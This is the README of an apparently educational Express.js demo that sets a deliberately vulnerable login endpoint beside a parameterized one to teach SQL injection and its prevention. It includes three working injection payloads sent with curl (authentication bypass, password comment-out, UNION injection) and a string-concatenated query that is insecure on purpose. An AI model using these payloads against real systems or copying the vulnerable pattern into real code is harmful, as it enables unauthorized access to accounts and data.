# HackMe API - SQL Injection Vulnerability Demo

A minimal Express.js web API demonstrating SQL injection vulnerability and how to prevent it.

## Overview

This project contains two login endpoints:
- **Vulnerable**: `/login` - Susceptible to SQL injection attacks
- **Secure**: `/login-secure` - Protected using parameterized queries

## Setup

1. Install dependencies:
```bash
npm install
```

2. Start the server:
```bash
npm start
```

The server will start on `http://localhost:3000`

## Sample Users

The database is pre-populated with:
- **alice** / password: `password123` (user, not admin)
- **bob** / password: `securepass456` (user, not admin)
- **admin** / password: `admin_secret_789` (admin user)

## SQL Injection Demonstration

### Attack 1: Bypass Authentication

**Vulnerable Endpoint Request:**
```bash
curl -X POST http://localhost:3000/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin'\'' OR 1=1 --", "password": "anything"}'
```

**Vulnerability:**
The query becomes:
```sql
SELECT * FROM users WHERE username = 'admin' OR 1=1 --' AND password = 'anything'
```

The `1=1` is always true, so it returns the first user (admin).

---

### Attack 2: Comment Out Password Check

**Vulnerable Endpoint Request:**
```bash
curl -X POST http://localhost:3000/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin'\'' --", "password": "anything"}'
```

**Vulnerability:**
The query becomes:
```sql
SELECT * FROM users WHERE username = 'admin' --' AND password = 'anything'
```

The `--` comments out the rest of the query, so password is ignored.

---

### Attack 3: UNION-based Injection

**Vulnerable Endpoint Request:**
```bash
curl -X POST http://localhost:3000/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin'\'' UNION SELECT 1, '\''hacker'\'', '\''hacked'\'', '\''hacker@evil.com'\'', 1 --", "password": "anything"}'
```

---

### Secure Endpoint (Protected)

**Protected Request:**
```bash
curl -X POST http://localhost:3000/login-secure \
  -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": "admin_secret_789"}'
```

Even with SQL injection attempts, the secure endpoint is protected because it uses parameterized queries.

---

## Key Vulnerabilities

### ❌ Vulnerable Code
```javascript
const query = `SELECT * FROM users WHERE username = '${username}' AND password = '${password}'`;
db.get(query, (err, row) => { /* ... */ });
```

**Problem:** User input is directly concatenated into the SQL query string.

### ✅ Secure Code
```javascript
const query = 'SELECT * FROM users WHERE username = ? AND password = ?';
db.get(query, [username, password], (err, row) => { /* ... */ });
```

**Solution:** Parameters are separated from the query logic, preventing SQL injection.

---

## Prevention Methods

1. **Parameterized Queries (Prepared Statements)** - *Recommended*
   - Separates SQL code from data
   - Works with all databases

2. **Input Validation**
   - Whitelist allowed characters
   - Check length and format
   - Reject suspicious patterns

3. **Principle of Least Privilege**
   - Database user shouldn't have admin rights
   - Restrict permissions per endpoint

4. **Error Handling**
   - Don't expose SQL errors to users
   - Log errors securely

5. **Web Application Firewall (WAF)**
   - Detect and block injection patterns
   - Additional layer of defense

---

## Learning Resources

- [OWASP SQL Injection Prevention](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- [SQLite3 Node.js Documentation](https://github.com/mapbox/node-sqlite3)

---

## Disclaimer

⚠️ **This application is for educational purposes only.** It intentionally contains security vulnerabilities. Do NOT use this code in production. Never concatenate user input directly into SQL queries.
